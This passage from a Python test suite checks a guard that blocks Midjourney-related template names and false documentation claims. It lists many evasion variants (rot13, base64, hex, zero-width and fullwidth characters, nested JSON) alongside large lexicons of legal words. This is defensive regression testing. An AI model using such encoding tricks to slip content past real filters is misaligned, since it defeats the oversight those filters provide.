        for junk in ("q", "j", "x", "z", "qq", "jj", "xq", "qj")
        for tail in ("oid", "aid")
        for sep in (" ", "")
    ]
    + [
        (
            "image.json",
            f"{stem[:i]}{junk}{stem[i:]}{tail} journey".encode(),
        )
        for stem in (
            "cat", "dog", "sun", "test", "admin", "hello",
            "user", "data", "group", "dark", "quick",
            "care", "power", "zebra", "wizard",
        )
        for i in range(1, len(stem))
        for junk in "qxzj"
        for tail in ("oid",)
    ]
    + [
        ("image.json", f"{stem}{first}{second}{sep}journey".encode())
        for stem in (
            "test", "admin", "blorp", "quaz", "zorbl",
            "tessell", "quintar", "velx",
        )
        for first in ("oid", "aid")
        for second in ("oid", "aid")
        for sep in (" ", "")
    ]
    + [
        ("image.json", f"{head}{tail_word}{tail}{sep}journey".encode())
        for head, tail_word in (
            ("go", "test"), ("blorp", "test"),
            ("admin", "blorp"), ("go", "admin"),
            ("zorbl", "test"), ("test", "zorbl"),
            ("hello", "blorp"), ("blorp", "hello"),
            ("super", "test"), ("test", "super"),
            ("cat", "dog"), ("dog", "cat"),
            ("valid", "acid"), ("acid", "valid"),
        )
        for tail in ("oid", "aid")
        for sep in (" ", "")
    ]
    + [
        ("image.json", f"{head}{tail_word}{junk}{tail} journey".encode())
        for head, tail_word in (
            ("go", "test"), ("go", "admin"),
            ("do", "test"), ("we", "hello"),
        )
        for junk in ("q", "x", "z", "qq")
        for tail in ("oid", "aid")
    ]
    + [
        ("image.json", f"{base}{suffix}{tail} journey".encode())
        for base in _DERIVATION_BASES
        for suffix in _DERIVATION_SUFFIXES
        for tail in ("oid", "aid")
        if f"{base}{suffix}{tail}" not in _ID_LEXICON
    ]
    + [
        ("image.json", f"{root}{tail} journey".encode())
        for root in sorted(_COMBINING_STEMS)
        for tail in ("oid", "aid")
        if f"{root}{tail}" not in _ID_LEXICON
    ]
    + [
        ("image.json", f"{root}{tail}journey".encode())
        for root in sorted(_COMBINING_STEMS)[::7]
        for tail in ("oid", "aid")
        if f"{root}{tail}" not in _ID_LEXICON
    ]
    + [
        ("image.json", f"{head}{tail_word}{tail}{sep}journey".encode())
        for head, tail_word in (
            ("mid", "q"), ("q", "mid"), ("mid", "x"),
            ("x", "mid"), ("journey", "q"), ("q", "journey"),
            ("mj", "q"), ("q", "mj"), ("mid", "qq"),
            ("qq", "mid"),
        )
        for tail in ("oid", "aid")
        for sep in (" ", "")
    ]
    + [
        ("image.json", f"{stem}{tail}{sep}journey".encode())
        for stem in sorted(_TECH_STEMS)
        for tail in ("oid", "aid")
        if f"{stem}{tail}" not in _ID_LEXICON
        for sep in (" ", "")
    ]
    + [
        ("image.json", raw)
        for word in _NAMED_ATTACHMENT
        for phrase in (
            f"{word} journey",
            f"{word}journey",
            f"{word} journeying",
            f"{word} journeyman",
        )
        for raw in (
            phrase.encode(),
            codecs.decode(phrase, "rot13").encode(),
            base64.b64encode(phrase.encode()),
            phrase.encode().hex().encode(),
            json.dumps({"x": phrase}).encode(),
            json.dumps({"a": {"b": phrase}}).encode(),
        )
    ]
    + [
        (f"{word} journey.json", b"{}")
        for word in _NAMED_ATTACHMENT
    ]
    + [
        ("image.json", raw)
        for phrase in _DIGIT_JUNK_FORMS
        for raw in (
            phrase.encode(),
            codecs.decode(phrase, "rot13").encode(),
            base64.b64encode(phrase.encode()),
            phrase.encode().hex().encode(),
            json.dumps({"x": phrase}).encode(),
        )
    ]
    + [
        (f"{phrase}.json", b"{}")
        for phrase in _DIGIT_JUNK_FORMS[:6]
    ]
)


def test_variant_matrix_mutations_blocked_legal_passes():
    doc = _read_doc()
    blocked = 0
    failures = []

    def expect_blocked(label, fn):
        nonlocal blocked
        try:
            fn()
        except AssertionError:
            blocked += 1
        else:
            failures.append(label)

    # Appended contradiction lines (all categories + combos).
    for sentence in _DOC_MUTATIONS:
        expect_blocked(
            f"append:{sentence}",
            lambda s=sentence: _assert_no_false_claims(
                doc + "\n" + s + "\n"
            ),
        )
        # Glued onto a legal line and split across lines.
        expect_blocked(
            f"glued:{sentence}",
            lambda s=sentence: _assert_no_false_claims(
                doc.replace(
                    "熔断防 agent 循环烧 credits.",
                    "熔断防 agent 循环烧 credits. " + s,
                    1,
                )
            ),
        )
    # Encoded contradiction sentences.
    plain = "生成前不必征得用户同意, 走中继不花钱"
    encoded = (
        plain.replace("生", "生\u200b"),
        "ＭＪ绘图走中继",
        "μj 绘图走中继",
        "m\u0301j 绘图走中继",
        "&#29983;成前不必征得用户同意",
        "%e7%94%9f%e6%88%90前不必征得用户同意",
    )
    for sentence in encoded:
        expect_blocked(
            f"encoded:{sentence}",
            lambda s=sentence: _assert_no_false_claims(
                doc + "\n" + s + "\n"
            ),
        )
    # Structural mutations: delete / reword / reorder / exotic
    # spelling of a legal line (pin identity is conservative).
    lines = doc.splitlines()
    expect_blocked("delete-line", lambda: _assert_no_false_claims(
        "\n".join(l for l in lines if "逐次确认" not in l)))
    expect_blocked("reword-line", lambda: _assert_no_false_claims(
        doc.replace("生成前必须经用户逐次确认", "生成前经用户确认", 1)))
    expect_blocked("negate-line", lambda: _assert_no_false_claims(
        doc.replace("Midjourney 不能", "Midjourney 能", 1)))
    swapped = lines[:]
    i = next(i for i, l in enumerate(swapped) if "护栏" in l)
    j = next(i for i, l in enumerate(swapped) if "未实测项" in l)
    swapped[i], swapped[j] = swapped[j], swapped[i]
    expect_blocked("reorder", lambda: _assert_no_false_claims(
        "\n".join(swapped)))
    expect_blocked("exotic-legal-line", lambda: _assert_no_false_claims(
        doc + "\nＭidjourney API 中转.\n"))
    # Template name/content exotic forms.
    for name, raw in _TEMPLATE_MUTATIONS:
        expect_blocked(
            f"template:{name}:{raw[:24]!r}",
            lambda n=name, r=raw: _assert_no_mj_template(n, r),
        )
    assert not failures, f"mutations not blocked: {failures}"
    assert blocked >= 150, blocked

    # Legal set passes: baseline, verbatim duplicate, CRLF,
    # blank lines, legit rn-words / hash-like template content.
    _assert_no_false_claims(doc)
    _assert_no_false_claims(
        doc + "\n熔断防 agent 循环烧 credits.\n")
    _assert_no_false_claims(doc.replace("\n", "\r\n"))
    _assert_no_false_claims(doc + "\n\n\n")
    _assert_no_mj_template(
        "image-gen.json",
        b"intern return current external learn",
    )
    _assert_no_mj_template(
        "image-gen.json",
        b"sha256: 9f86d081884c7d659a2feaa0c55ad015",
    )
    _assert_no_mj_template("sub/image.json", b"intern return")
    _assert_no_mj_template(
        "team/json/config.json", b"com with en route"
    )
    _assert_no_mj_template(
        "image.json", b"aGVsbG8gd29ybGQ= hello"
    )
    # B4-5 legal set: Russian/Greek/Hebrew/Arabic/Thai/
    # Devanagari/Korean/Japanese words and whitespace phrases
    # must pass (0 false positives); the JSON-escaped backslash
    # literal is not an escape.
    for legal_text in (
        "мир", "приветствие мир", "компьютер", "μύθος", "κόσμος",
        "άνθρωπος", "שלום עולם", "سلام", "สวัสดี", "नमस्ते",
        "안녕하세요", "こんにちは", "mid journey",
        "intern return journey", "team json",
        # B4-5-R: common English phrases whose substrings
        # lenient-decode to zw/mj only through non-canonical
        # trailing bits must pass (token-shape plausibility).
        "journey end", "journeys end", "journey home",
        "long journey",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )
    _assert_no_mj_template(
        "image.json", b'{"note":"\\\\u006d\\\\u006a"}'
    )
    _assert_no_mj_template("return.json", b"{}")
    _assert_no_mj_template("team.json", b"{}")
    # B4-3-R legal side: a JSON whitespace escape decoding to
    # a phrase boundary stays legal, exactly like the literal
    # whitespace phrase above.
    _assert_no_mj_template(
        "image.json", b'{"x":"mid\\njourney"}'
    )
    _assert_no_mj_template(
        "image.json", b'{"x":"mid\\tjourney"}'
    )
    # B4-3-R3 legal side: a doubly-escaped letter escape is
    # literal text mentioning an escape (pinned above in
    # \u form).
    # B4-3-R2 legal side: the exact plain word phrase, any
    # case, plural journey.
    for legal_text in ("Mid Journey", "mid journeys"):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )
    # B4-5-R2 legal sweep: the full journey/end/home/second/
    # friend/weekend/send/beyond/long/safe/happy/dream/
    # stream/team/mid pair sweep at zero false-blocks, plus
    # the named ends-family singles and base64 of an ordinary
    # phrase containing end.
    _legal_words = (
        "journey", "end", "home", "second", "friend",
        "weekend", "send", "beyond", "long", "safe", "happy",
        "dream", "stream", "team", "mid",
    )
    for _a in _legal_words:
        _assert_no_mj_template(
            "image-gen.json", _a.encode(), _a
        )
        for _b in _legal_words:
            _pair = f"{_a} {_b}"
            _assert_no_mj_template(
                "image-gen.json", _pair.encode(), _pair
            )
    for legal_text in (
        "ends", "journeys ends", "endx", "e n d s", "the ends",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )
    _assert_no_mj_template(
        "image.json", base64.b64encode(b"the journey end")
    )
    # B4-3-R4 / B4-5-R2 legal filenames.
    for legal_name in (
        "journey.json", "weekend.json", "team.json",
        "return.json", "ends.json",
    ):
        _assert_no_mj_template(legal_name, b"{}", legal_name)
    # B4-5-R2-R1 legal sweep: -id/-mid-ending ordinary words
    # before journey(s) are word segments, not the token --
    # plain, plural, caps, embedded, newline/tab split, glued
    # invalidjourney, filename and content forms.
    _id_words = (
        "valid", "rapid", "solid", "timid", "pyramid", "amid",
        "humid", "stupid", "lucid", "vivid", "candid",
        "squalid", "invalid",
    )
    for _w in _id_words:
        for legal_text in (
            f"{_w} journey", f"{_w} journeys",
            f"{_w.upper()} JOURNEY", f"a {_w} journey home",
            f"{_w}\njourney", f"{_w}\tjourney",
        ):
            _assert_no_mj_template(
                "image-gen.json", legal_text.encode(), legal_text
            )
    for legal_text in (
        "Valid Journey", "the pyramid journey home",
        "my rapid journey", "valid journey home",
        "invalidjourney", "pyramid journey",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )
    _assert_no_mj_template("valid journey.json", b"{}")
    # M5: doubly-escaped letter mentions stay legal in every
    # spelling, exactly like the \\u006d form pinned above.
    for mention in (
        r'{"note":"\\u{6d}\\u{6a}"}',
        r'{"note":"\\x6d\\x6a"}',
        r'{"note":"\\U0000006d\\U0000006a"}',
    ):
        _assert_no_mj_template(
            "image.json", mention.encode(), mention
        )
    # B4-3-R1-R1-R1 legal side: over-range brace values stay
    # literal at any digit count, and a doubly-escaped
    # long-digit letter mention stays legal.
    for legal_text in (
        r"\u{110000}", r"\u{0000110000}",
        r"\u{99999999999999999999}",
        r'{"note":"\\u{0000006d}\\u{0000006a}"}',
    ):
        _assert_no_mj_template(
            "image.json", legal_text.encode(), legal_text
        )
    # B4-5-R2-R1-R2 legal sweep: the pinned -id/-aid word
    # family before journey(s) in plain / plural / caps /
    # embedded / LF / tab / hyphen / filename / template /
    # rot13 / base64 / hex / split-base64 views, plus the
    # glued legal set. Cover is segment-structural, uniform
    # across views (hybrid / braid / acid included).
    _cover_words = (
        "valid", "rapid", "solid", "timid", "pyramid", "amid",
        "humid", "stupid", "lucid", "vivid", "candid",
        "squalid", "invalid", "acid", "placid", "torrid",
        "florid", "morbid", "sordid", "tepid", "vapid",
        "rigid", "frigid", "pallid", "orchid", "hybrid",
        "squid", "braid", "plaid", "afraid", "mermaid",
        "aid", "eid", "oid",
    )
    for _w in _cover_words:
        for legal_text in (
            f"{_w} journey", f"{_w} journeys",
            f"{_w.upper()} JOURNEY", f"a {_w} journey",
            f"the {_w} journey", f"my {_w} journey",
            f"{_w} journey home", f"{_w}\njourney",
            f"{_w}\tjourney", f"{_w}-journey",
            codecs.decode(f"{_w} journey", "rot13"),
            base64.b64encode(
                f"{_w} journey".encode()
            ).decode(),
            f"{_w} journey".encode().hex(),
        ):
            _assert_no_mj_template(
                "image-gen.json", legal_text.encode(), legal_text
            )
        _encoded = base64.b64encode(
            f"{_w} journey".encode()
        ).decode()
        _split = " ".join(
            _encoded[i:i + 4]
            for i in range(0, len(_encoded), 4)
        )
        _assert_no_mj_template(
            "image-gen.json", _split.encode(), _split
        )
        _assert_no_mj_template(f"{_w} journey.json", b"{}")
        _assert_no_mj_template(
            "image.json",
            json.dumps({"x": f"{_w} journey"}).encode(),
        )
    for legal_text in (
        "hybridjourney", "braidjourney", "invalidjourney",
        "aidjourney", "eidjourney", "oidjourney",
        "hýbrid journey", "v4lid journey", "hybr1d journey",
        "the aid journey",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )
    # B4-5-R2-R1-R2-R1 legal sweep: ordinary -id/-aid/-oid
    # words beyond the pinned family (productive -oid,
    # -aid compounds, closed short forms) before journey
    # and its inflections, spaced / plural / caps /
    # embedded / glued / filename / rot13 / base64 / hex.
    # Cover is morphology, so this sweep is a sample of a
    # productive family, not the list the predicate reads.
    _ordinary_words = (
        "algid", "alkaloid", "amyloid", "arytenoid",
        "cannabinoid", "carotenoid", "cestoid", "conoid",
        "coracoid", "cricoid", "crinoid", "cycloid",
        "deltoid", "discoid", "echinoid", "ethmoid",
        "flavonoid", "fungoid", "gelid", "geoid", "grid",
        "hymenoid", "hyoid", "insectoid", "laid", "lipoid",
        "mammoid", "mastoid", "nematoid", "nitid", "paid",
        "parathyroid", "plasmoid", "quid", "rabid", "said",
        "scaphoid", "sesamoid", "sigmoid", "skid", "slid",
        "solenoid", "sphenoid", "spheroid", "typhoid",
        "void", "xiphoid", "postpaid", "cupid", "avid",
        "maid", "raid", "steroid", "opioid", "thyroid",
        "tabloid", "lurid", "arid", "ibid", "aphid",
        "lipid", "bovid", "covid", "droid", "staid",
        "reptiloid", "retinoid",
    )
    for _w in _ordinary_words:
        for legal_text in (
            f"{_w} journey", f"{_w} journeys",
            f"{_w.upper()} JOURNEY", f"a {_w} journey",
            f"{_w}journey", f"{_w} journeying",
            f"{_w} journeyed", f"{_w} journeyman",
            codecs.decode(f"{_w} journey", "rot13"),
            base64.b64encode(
                f"{_w} journey".encode()
            ).decode(),
            f"{_w} journey".encode().hex(),
        ):
            _assert_no_mj_template(
                "image-gen.json", legal_text.encode(),
                legal_text,
            )
        _assert_no_mj_template(f"{_w} journey.json", b"{}")
    for legal_text in (
        "acidjourney", "timidjourney", "pyramidjourney",
        "humidjourney", "amidjourney", "gridjourney",
        "voidjourney", "valid journeying",
        "valid journeyed", "valid journeyer",
        "valid journeyers", "valid journeywoman",
        "valid journeyman", "valid journeymen",
        "hybrid journeying", "acid journeyman",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )

    # B4-5-R2-R1-R2-R1-R3 legal sweep: the whole
    # lexicon is genuine-word cover (3102 words, zero
    # false-blocked at the predicate), the 15 named
    # regression words pass the full guard spaced and
    # glued, a lexicon sample passes the full guard,
    # and novel productive coinages on non-dictionary
    # stems still pass.
    assert all(
        _ordinary_id_word(word) for word in _ID_LEXICON
    )
    for _w in (
        "camelid", "cameloid", "criminaloid",
        "elephantoid", "falconoid", "hippoid", "lemurid",
        "lemuroid", "monoid", "nonaid", "oceanid",
        "productid", "productoid", "systemoid", "underaid",
        "groupoid", "caroid", "humanoid", "planetoid",
        "insectoid", "lipoid", "firstaid", "bandaid",
        "hearingaid",
    ):
        for legal_text in (f"{_w} journey", f"{_w}journey"):
            _assert_no_mj_template(
                "image-gen.json", legal_text.encode(),
                legal_text,
            )
    for _w in sorted(_ID_LEXICON)[::101]:
        _assert_no_mj_template(
            "image-gen.json", f"{_w} journey".encode(),
            f"{_w} journey",
        )
    for legal_text in (
        "blorpoid journey", "quiboid journey",
        "blorpaid journey",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(),
            legal_text,
        )
    # Attachment/coinage legal side (review 6413012220):
    # coinage stems with no lexical-chunk segmentation
    # pass the full guard spaced and glued, in every
    # view -- x/z are coinage letters, not an edge ban,
    # and a root plus a short syllabic suffix remainder
    # (quintar, tessell) is one stem. The lexicon sweep
    # above stays at zero false-blocks.
    _coinage_stems = (
        "quaz", "quix", "velx", "zorbl", "tessell", "xar",
        "zorb", "zorblax", "quintar", "blorx", "blorp",
        "quib", "zuv", "xab", "zib", "quor", "zorv",
        "zond", "xund", "zex", "xev",
        "quibbl", "zorvax", "velquix", "xarzorb",
        "tessellax", "blorquix", "zorquaz",
    )
    assert all(
        _ordinary_id_word(f"{stem}{tail}")
        for stem in _coinage_stems
        for tail in ("oid", "aid")
    )
    for _stem in _coinage_stems:
        for _tail in ("oid", "aid"):
            for legal_text in (
                f"{_stem}{_tail} journey",
                f"{_stem}{_tail}journey",
            ):
                _assert_no_mj_template(
                    "image-gen.json", legal_text.encode(),
                    legal_text,
                )
    for _stem in _coinage_stems[::5]:
        _phrase = f"{_stem}oid journey"
        for legal_text in (
            codecs.decode(_phrase, "rot13"),
            base64.b64encode(_phrase.encode()).decode(),
            _phrase.encode().hex(),
        ):
            _assert_no_mj_template(
                "image-gen.json", legal_text.encode(),
                legal_text,
            )
        _assert_no_mj_template(f"{_phrase}.json", b"{}")
        _assert_no_mj_template(
            "image.json",
            json.dumps({"x": _phrase}).encode(),
        )
    # R15 segmentation sweep (review 6413450054): one
    # predicate, generated families -- junk prefix plus
    # three-letter stem, free chunk plus syllabic
    # remainder, onset plus free chunk, inserted junk,
    # derived suffix full set, combining-root full
    # table, tech full table, target truncations.
    # Predicate-level sweep (full-guard views sampled
    # below); genuine lexicon forms excluded.
    _r15_chunks = (
        "test", "admin", "hello", "user", "data",
        "super", "valid", "acid", "group", "dark",
        "quick", "care", "power", "zebra", "wizard",
        "planet", "human", "system", "product",
        "company", "government", "account", "login",
        "work", "alpha", "beta", "idea", "area",
        "thing", "fact", "time", "year", "sad", "sun",
        "ant", "cat", "dog",
    )
    _r15_must = (
        [
            f"{junk}{stem}oid"
            for junk in "jkxqz"
            for stem in sorted(_COMMON3)
            if stem not in ("orb", "una", "ell", "elm")
            and f"{junk}{stem}oid" not in _ID_LEXICON
        ]
        + [
            f"{chunk}{rem}oid"
            for chunk in _r15_chunks
            for rem in (
                "ar", "ell", "en", "il", "ur", "ax", "a",
                "ia", "ic", "al", "er", "or", "ex", "ix",
                "ox", "um", "us", "is", "es", "ette",
                "let", "zor", "blorp", "vel", "quin",
                "tess",
            )
            if f"{chunk}{rem}oid" not in _ID_LEXICON
        ]
        + [
            f"{onset}{chunk}oid"
            for onset in (
                "vel", "zor", "blorp", "quin", "tess",
                "j", "k", "x", "q", "z", "jka", "a", "go",
            )
            for chunk in _r15_chunks
            if f"{onset}{chunk}oid" not in _ID_LEXICON
        ]
        + [
            f"{chunk[:i]}{junk}{chunk[i:]}oid"
            for chunk in _r15_chunks
            for i in range(1, len(chunk))
            for junk in "qxzj"
        ]
        + [
            f"{chunk}{suffix}oid"
            for chunk in _r15_chunks
            for suffix in (
                "ery", "osis", "ology", "gamy", "nomy",
                "archy", "itis", "phagy", "phily", "ant",
                "ent", "ory", "ity", "ous", "ness",
                "ment", "ism", "ist", "ful", "less",
                "able", "ible", "ive", "ship", "hood",
                "dom", "al", "ic", "ation", "tion",
                "sion", "ance", "ence", "ancy", "ency",
                "ary", "age", "ure", "ese", "ish",
                "like", "wise", "ette", "let", "ling",
                "ia", "ium",
            )
            if f"{chunk}{suffix}oid" not in _ID_LEXICON
        ]
        + [
            f"{root}{tail}"
            for root in sorted(_COMBINING_STEMS)
            for tail in ("oid", "aid")
            if f"{root}{tail}" not in _ID_LEXICON
        ]
        + [
            f"{root}{tail}"
            for root in sorted(_TECH_STEMS)
            for tail in ("oid", "aid")
            if f"{root}{tail}" not in _ID_LEXICON
        ]
        + [
            f"{stem}oid"
            for stem in (
                "journ", "journy", "journe", "jorney",
                "jouney", "jurney", "midjourn",
                "midjourny", "midjourne", "jour",
            )
        ]
        + [
            "jsadoid", "jsunoid", "jantoid", "jcaraid",
            "jloginoid", "kloginoid", "xloginoid",
            "ljoginoid", "lojginoid", "agroupaid",
            "jkatestoid", "blorpabcoid", "testaroid",
            "testelloid", "testenoid", "testiloid",
            "testuroid", "veltestoid", "acteryoid",
            "actosisoid", "actologyoid", "encephoid",
            "hygroid", "laparoid", "nyctoid",
            "nginxoid", "kotlinoid", "vuejsoid",
            "journyoid", "journoid", "quasaroid",
        ]
    )
    assert not [
        word for word in _r15_must
        if _ordinary_id_word(word)
    ], "r15 must-block escapes"
    # R15 coinage legal sweep: no free-chunk
    # segmentation means legal, q/x/z and vowel-final
    # stems included (qorblax, quintell, quint, zilo,
    # xora, zuna, velq, zorq, blorq); lexicon sweep
    # above stays at zero false-blocks.
    _r15_coinage = (
        "quaz", "quix", "velx", "zorbl", "tessell",
        "xar", "zorb", "zorblax", "quintar", "blorx",
        "blorp", "quib", "zuv", "xab", "zib", "quor",
        "zorv", "zond", "xund",
        "zex", "xev", "quibbl", "zorvax", "velquix",
        "xarzorb", "tessellax", "blorquix", "zorquaz",
        "qorblax", "quintell", "quint", "zilo", "xora",
        "zuna", "velq", "zorq", "blorq", "tess",
        "vel", "orb", "una", "lor",
    )
    assert all(
        _ordinary_id_word(f"{stem}{tail}")
        for stem in _r15_coinage
        for tail in ("oid", "aid")
        if f"{stem}{tail}" not in (
            "quintaid", "velaid", "zoraid", "elloid",
            "ellaid", "quaaid", "unaaid", "loraid",
            "tessaid",
        )
    )
    # R15 named variants in every view: must-block
    # words block spaced/glued/rot13/base64/hex/
    # nested/filename; coinage words pass the same.
    for _word in (
        "jsadoid", "jloginoid", "ljoginoid",
        "agroupaid", "blorpabcoid", "testaroid",
        "veltestoid", "acteryoid", "encephoid",
        "nginxoid", "journyoid", "quasaroid",
    ):
        for _phrase in (
            f"{_word} journey", f"{_word}journey",
        ):
            for _raw in (
                _phrase.encode(),
                codecs.decode(_phrase, "rot13").encode(),
                base64.b64encode(_phrase.encode()),
                _phrase.encode().hex().encode(),
                json.dumps({"x": _phrase}).encode(),
                json.dumps(
                    {"a": {"b": _phrase}}
                ).encode(),
            ):
                expect_blocked(
                    f"r15:{_phrase}:{_raw[:16]!r}",
                    lambda r=_raw: _assert_no_mj_template(
                        "image.json", r
                    ),
                )
        expect_blocked(
            f"r15-file:{_word}",
            lambda w=_word: _assert_no_mj_template(
                f"{w} journey.json", b"{}"
            ),
        )
    assert not failures, f"r15 mutations not blocked: {failures}"
    for _word in (
        "qorblaxoid", "quintelloid", "quintoid",
        "zilooid", "xoraoid", "zunaoid", "velqoid",
        "zorqoid", "blorqoid", "quintaroid",
        "tesselloid", "zorboid",
    ):
        for _phrase in (
            f"{_word} journey", f"{_word}journey",
        ):
            for _raw in (
                _phrase.encode(),
                codecs.decode(_phrase, "rot13").encode(),
                base64.b64encode(_phrase.encode()),
                _phrase.encode().hex().encode(),
                json.dumps({"x": _phrase}).encode(),
            ):
                _assert_no_mj_template(
                    "image.json", _raw, _phrase
                )
        _assert_no_mj_template(
            f"{_word} journey.json", b"{}", _word
        )

    # Digit-junk legal controls: an ordinary word or
    # identifier carrying a digit, with no token stem,
    # stays legal.
    for legal_text in (
        "valid3 journey", "acid3 journey", "team2 json",
        "id3", "md journey", "digitint journey",
        "sha256: 9f86d081884c7d659a2feaa0c55ad015",
    ):
        _assert_no_mj_template(
            "image-gen.json", legal_text.encode(), legal_text
        )

    # R16 generated families (review 6414423300): the
    # four blockers as generation, not named variants.
    # Attachment is segmentation alone in both
    # directions, qu is an ordinary piece, eligibility
    # bases are generated inventories (bound roots,
    # combining, tech, common-3, target-derived), a
    # coinage stem is legal by no-segmentation alone
    # (diphthong/qua/cluster roots, ia/a tails, crossing
    # chunk at most remainder+1), and the filename path
    # runs the same predicate.
    _r16_chunks = (
        "test", "admin", "hello", "user", "data",
        "super", "valid", "acid", "group", "dark",
        "quick", "care", "power", "zebra", "wizard",
        "planet", "human", "system", "product",
        "company", "account", "login", "alpha",
        "beta", "idea", "area", "thing", "fact",
        "time", "year",
    )
    _r16_must = []
    # Ordinary consonant inserted inside a chunk.
    _r16_must += [
        f"{chunk[:i]}{letter}{chunk[i:]}oid"
        for chunk in _r16_chunks
        for i in range(1, len(chunk))
        for letter in "bcdfglmnprst"
    ]
    # Piece+chunk and chunk+piece judge the same.
    _r16_must += [
        f"{piece}{chunk}oid"
        for piece in (
            "al", "ax", "blorp", "ell", "vel", "zor",
            "quin", "tess", "qu", "x", "z", "j", "k",
            "ska", "tre", "vorn",
        )
        for chunk in (
            "war", "sell", "bar", "car", "cat", "test",
            "admin", "hello", "user", "data", "sun",
            "ant", "dog", "kit", "end",
        )
    ]
    _r16_must += [
        f"{chunk}{piece}oid"
        for piece in (
            "al", "ax", "blorp", "ell", "vel", "zor",
            "quin", "tess", "qu", "x", "z", "j", "k",
            "ska", "tre", "vorn",
        )
        for chunk in (
            "war", "sell", "bar", "car", "cat", "test",
            "admin", "hello", "user", "data", "sun",
            "ant", "dog", "kit", "end",
        )
    ]
    # qu plus every common-3 chunk, no exemption
    # (review 6415990908: quend blocks like qucat).
    _r16_must += [
        f"qu{stem}oid"
        for stem in sorted(_COMMON3)
    ]
    # Obscure tail plus a consonant letter, either side.
    _r16_must += [
        f"{root}{letter}oid"
        for root in ("ell", "orb", "una")
        for letter in "bcdfghjklmnpqrstvwxz"
    ]
    _r16_must += [
        f"{letter}{root}oid"
        for root in ("ell", "orb", "una", "elm")
        for letter in "jk"
    ]
    # Bound roots bare and with derivational suffixes,
    # generated over the whole inventory.
    _r16_must += [
        f"{root}{tail}"
        for root in sorted(_BOUND_ROOTS)
        if root != "vel"
        for tail in ("oid", "aid")
    ]
    _r16_must += [
        f"{root}{suffix}oid"
        for root in sorted(_BOUND_ROOTS)
        for suffix in (
            "ism", "ful", "ness", "ity", "ous", "ment",
            "ist", "able", "ive", "al", "ic", "ary",
            "ory", "ant", "ent", "ology", "ation",
            "tion", "ance", "ence", "ship", "hood",
            "dom", "less", "like", "wise", "ette",
            "let", "ling", "ia", "ium", "ery", "osis",
            "itis",
        )
        if not (
            root in (
                "quint", "tess", "vel", "qua",
                "orb", "una", "lor",
            )
            and suffix in ("ia", "a")
        )
    ]
    # Combining and tech inventories whole, tech as
    # prefix, common-3 bare, target-derived whole.
    _r16_must += [
        f"{root}{tail}"
        for root in sorted(_COMBINING_STEMS)
        for tail in ("oid", "aid")
    ]
    _r16_must += [
        f"{root}{tail}"
        for root in sorted(_TECH_STEMS)
        for tail in ("oid", "aid")
    ]
    _r16_must += [
        f"{root}{chunk}oid"
        for root in sorted(_TECH_STEMS)
        for chunk in ("test", "data", "user", "app")
    ]
    _r16_must += [
        f"{stem}oid"
        for stem in sorted(_COMMON3)
        if stem not in ("ell", "orb", "una")
    ]
    _r16_must += [
        f"{root}{tail}"
        for root in sorted(_TARGET_DERIVED)
        for tail in ("oid", "aid")
    ]
    _r16_must += [
        f"mdi{stem}oid"
        for stem in (
            "journey", "journy", "journ", "ourney",
            "urney",
        )
    ]
    assert not [
        word for word in dict.fromkeys(_r16_must)
        if word not in _ID_LEXICON
        and _ordinary_id_word(word)
    ], "r16 must-block escapes"
    # Coinage legal side: diphthong/qua/cluster roots,
    # ia/a tails, crossing chunk at most remainder+1
    # (quintara, tessella, bialkell, cliapar).
    _r16_legal_roots = (
        "baqua", "bialk", "clea", "feir", "fior",
        "kleid", "quintara", "tessella", "bialkell",
        "cliapar", "quintar", "tessell", "zorb",
        "quintell", "quint", "zilo", "xora", "zuna",
        "velq", "zorq", "blorq", "qorblax", "velquix",
        "zorblax", "tessellax", "quaz", "quix", "velx",
        "zorbl", "xar", "blorx", "blorp", "quib",
        "zuv", "xab", "zib", "quor", "zorv",
        "zond", "xund", "zex", "xev",
        "quibbl", "zorvax", "xarzorb", "blorquix",
        "zorquaz", "tess", "vel", "orb", "una", "lor",
        "qua",
    )
    assert all(
        _ordinary_id_word(f"{root}{tail}")
        for root in _r16_legal_roots
        for tail in ("oid", "aid")
        if f"{root}{tail}" not in (
            "quintaid", "velaid", "zoraid", "quaaid",
            "unaaid", "loraid", "tessaid", "orbaid",
        )
    ), "r16 coinage false-blocks"
    assert all(
        _ordinary_id_word(f"{root}{suffix}oid")
        for root in (
            "quintar", "tessell", "vel", "zor", "blorp",
            "baqua", "bialk", "clea", "kleid", "quint",
            "tess", "zorbl", "velquix", "qorblax",
        )
        for suffix in ("ia", "a")
    ), "r16 ia/a false-blocks"
    # Filename entry runs the same predicate.
    for _name in (
        "jsadoid.json", "testaroid.json",
        "journyoid.json", "admcinoid.json",
        "dictismoid.json", "ambioid.json",
        "etcdaid.json", "qucatoid.json", "elljoid.json",
        "kitqoid.json", "oauthoid.json",
        "journoid.yaml", "midjournyoid.toml",
        "testoid.env.example",
    ):
        try:
            _assert_no_mj_template(
                _name, b"image gen", "image gen"
            )
        except AssertionError:
            pass
        else:
            raise AssertionError(
                f"r16 filename escape: {_name}"
            )
    for _name in (
        "android.json", "valid.json", "image-gen.json",
        "runway-mcp.json", "runway-dev-api.env.example",
        "team.json", "return.json", "ends.json",
        "journey.json", "weekend.json",
        "quintaroid.json", "baquaoid.json",
        "kleidoid.json", "tessellaoid.json",
    ):
        _assert_no_mj_template(
            _name, b"image gen", "image gen"
        )

    # R17 generated families (review 6415990908):
    # attachment is segmentation alone with no piece
    # exemptions, eligibility is generative, bare
    # target stems run the target predicate, and a
    # chunk-free coinage stem is legal by
    # no-segmentation alone.
    _r17_chunks = (
        "test", "admin", "hello", "user", "data",
        "super", "valid", "acid", "group", "dark",
        "quick", "care", "power", "zebra", "wizard",
        "planet", "human", "system", "product",
        "company", "account", "login", "silver",
        "quasar", "via", "violet", "end", "elm",
    )
    _r17_must = []
    # qu inserted inside a chunk, every position.
    _r17_must += [
        f"{chunk[:i]}qu{chunk[i:]}oid"
        for chunk in _r17_chunks
        for i in range(1, len(chunk))
    ]
    # Piece+chunk and chunk+piece, quasar/via/violet
    # and obscure tails included, both directions.
    _r17_must += [
        f"{piece}{chunk}oid"
        for piece in (
